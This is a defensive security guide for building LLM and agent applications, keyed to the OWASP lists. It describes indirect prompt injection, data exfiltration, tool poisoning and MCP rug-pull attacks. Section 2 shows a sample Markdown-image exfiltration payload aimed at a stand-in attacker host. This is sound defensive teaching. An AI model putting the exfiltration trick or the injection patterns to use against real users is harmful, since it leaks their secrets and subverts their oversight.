# Applications Integrating LLMs and Agents

Guidance for **building products** that incorporate LLM API calls, RAG, chatbots, tool calling, MCP servers/clients, or autonomous agents.

Related: OWASP Top 10 for LLM Applications 2025 / OWASP Top 10 for Agentic Applications 2026 / NIST SP 800-218A

## Contents
1. Core Mental Model
2. Handling LLM Outputs (Improper Output Handling)
3. Designing Assuming Prompt Injection
4. Tool and Agent Permissions
5. RAG and Memory
6. Secrets and System Prompts
7. Cost and DoS
8. Logging and Auditing
9. OWASP Risk Mapping

---

## 1. Core Mental Model

- **LLMs cannot reliably separate instructions from data.** Instructions embedded inside external content (web pages, emails, documents, issues, tool outputs, retrieved RAG passages) can hijack model behavior (**indirect prompt injection**). There is currently no complete prompt-level cure.
- Therefore, **never build security boundaries out of prompts.** "The system prompt forbids it" is not a security control. Enforce boundaries in deterministic code: authorization, allowlists, sandboxes, and human approval.
- Treat an LLM as a capable but gullible user who can be manipulated by external content.

## 2. Handling LLM Outputs

**Treat LLM output exactly like untrusted user input.**

| Output Destination | Defense |
|---|---|
| HTML / Markdown rendering | Escape HTML; sanitize rendered Markdown (DOMPurify). Guard against **data exfiltration via Markdown images/links** (`![](https://attacker/?q=<secret>)`) by restricting image origins via CSP `img-src` |
| SQL | Avoid executing raw LLM-generated SQL. If unavoidable, use a read-only DB user, Row-Level Security, allowlisted tables/views only, and strict query timeouts |
| Shell / code execution | Run inside a sandbox (container, gVisor, Firecracker, WASM) with restricted network and filesystem, never as root |
| File paths | Confine strictly under a base directory (→ `injection-and-input.md`) |
| URL fetching | Apply full SSRF defenses (→ `injection-and-input.md`) |
| Tool call arguments | Validate with JSON Schema (ranges, enums) and verify ownership of any referenced IDs |
| Input to another LLM | Explicitly delimit as untrusted data |
| `eval` / deserialization | Never perform |

```python
# BAD: blindly executing whatever JSON the LLM returns
action = json.loads(llm_output)
getattr(service, action["method"])(**action["args"])
# GOOD: only allowlisted tools, schema-validated args, authorized as the end user
TOOLS = {"get_order": GetOrderArgs}               # pydantic model
name = action.get("tool")
if name not in TOOLS:
    raise ToolNotAllowed(name)
args = TOOLS[name].model_validate(action.get("args", {}))
result = run_tool(name, args, acting_user=current_user)   # authorize as current_user
```

## 3. Designing Assuming Prompt Injection

- **Avoid the "lethal trifecta"**: never combine all three simultaneously: (1) access to sensitive data, (2) exposure to untrusted content, and (3) a channel to exfiltrate data externally (HTTP requests, sending email, loading external images, clickable links). If all three coexist, prompt injection can exfiltrate data. Remove at least one.
- Delimit untrusted content explicitly as data using tags or separators (limited effectiveness, but still helpful).
- Drop privileges after processing untrusted content (switch to read-only mode, remove outbound/write tools).
- **Require human approval for high-impact actions**: transfers/payments, deletions, external transmissions, permission changes, production modifications. In the approval prompt, explain concretely in plain language what will execute (not just "Proceed?").
- Isolate conversations and context per user and per tenant.

## 4. Tool and Agent Permissions

- **Least privilege**: Expose only the tools needed for the task. Prefer narrow, purpose-built tools over generic "arbitrary HTTP request", "arbitrary shell command", or "arbitrary SQL" tools.
- **Authorize server-side as the end user, not the LLM** (prevents confused deputy). Never let an agent run under a privileged service account to fetch data the end user is not permitted to see.
- Use short-lived, task-scoped credentials and inject them inside the tool implementation — never place credentials in prompts or agent context.
- Sandbox tool execution environments and restrict outbound network access with an allowlist.
- Cap agent loop iterations, tool call counts, execution time, and cost. Provide a kill switch.
- **MCP / Plugins**:
  - Only connect to trusted servers and pin versions.
  - Tool descriptions themselves are a prompt-injection vector (**tool poisoning**), and remote descriptions can change after approval (**rug pull**).
  - When building an MCP server, validate inputs in every tool and authorize as the caller. Even for local MCP servers, restrict file access and command execution scope. For remote MCP servers, implement OAuth 2.1 authorization and verify token `aud` (never blindly forward tokens meant for another server).
- Authenticate inter-agent communication and use typed messages; treat other agents' outputs as untrusted input.

## 5. RAG and Memory

- **Filter retrieval by user permissions at query time.** Putting all documents in one index and telling the LLM "don't answer from unauthorized documents" does not work. Filter by metadata (tenant ID, ACL) inside the retrieval query.
- Separate indexes or namespaces per tenant.
- Track provenance of ingested documents and tag untrusted sources (user uploads, web pages).
- Mask unnecessary secrets and personal data before indexing.
- Validate writes to long-term memory and isolate per user. Prevent agents from continuously re-ingesting their own outputs.

## 6. Secrets and System Prompts

- **Never put secrets (API keys, passwords, internal URLs, authorization rules) in system prompts.** Assume system prompts will leak.
- Keep LLM provider API keys strictly server-side; never call LLM APIs directly from browsers or mobile apps.
- Define policies for personal data in conversation logs and prompts (retention, training opt-out, log redaction).

## 7. Cost and DoS (Unbounded Consumption)

- Always set `max_tokens`. Cap input lengths (characters, tokens, attachment sizes).
- Enforce per-user and per-tenant rate limits plus daily/monthly token budgets.
- Cap agent loops, retries, and tool calls.
- Set timeouts and ensure streaming connections cannot stay open indefinitely.

## 8. Logging and Auditing

- Log prompts, invoked tools and arguments, results, and approval records (with sensitive values redacted).
- Maintain traceability from every tool execution back to the triggering user and request.
- Monitor and alert on anomalies (spikes in tool calls, repeated denials, high-volume outbound transmissions).

## 9. OWASP Risk Mapping

### OWASP Top 10 for LLM Applications 2025
| ID | Risk | Section in This Document |
|---|---|---|
| LLM01 | Prompt Injection | 3 |
| LLM02 | Sensitive Information Disclosure | 5, 6 |
| LLM03 | Supply Chain (models, datasets, plugins) | 4, `supply-chain-and-ci.md` (avoid pickle models; use safetensors) |
| LLM04 | Data and Model Poisoning | 5 |
| LLM05 | Improper Output Handling | 2 |
| LLM06 | Excessive Agency | 4 |
| LLM07 | System Prompt Leakage | 6 |
| LLM08 | Vector and Embedding Weaknesses | 5 |
| LLM09 | Misinformation | Cite grounding sources; require human review for critical decisions |
| LLM10 | Unbounded Consumption | 7 |

### OWASP Top 10 for Agentic Applications 2026
| ID | Risk | Section in This Document |
|---|---|---|
| ASI01 | Agent Goal Hijack | 3 |
| ASI02 | Tool Misuse & Exploitation | 4 |
| ASI03 | Identity & Privilege Abuse | 4 |
| ASI04 | Agentic Supply Chain Vulnerabilities | 4 (MCP) |
| ASI05 | Unexpected Code Execution | 2, 4 |
| ASI06 | Memory & Context Poisoning | 5 |
| ASI07 | Insecure Inter-Agent Communication | 4 |
| ASI08 | Cascading Failures | 4, 7 |
| ASI09 | Human-Agent Trust Exploitation | 3 (approval UI) |
| ASI10 | Rogue Agents | 4 (kill switch), 8 |
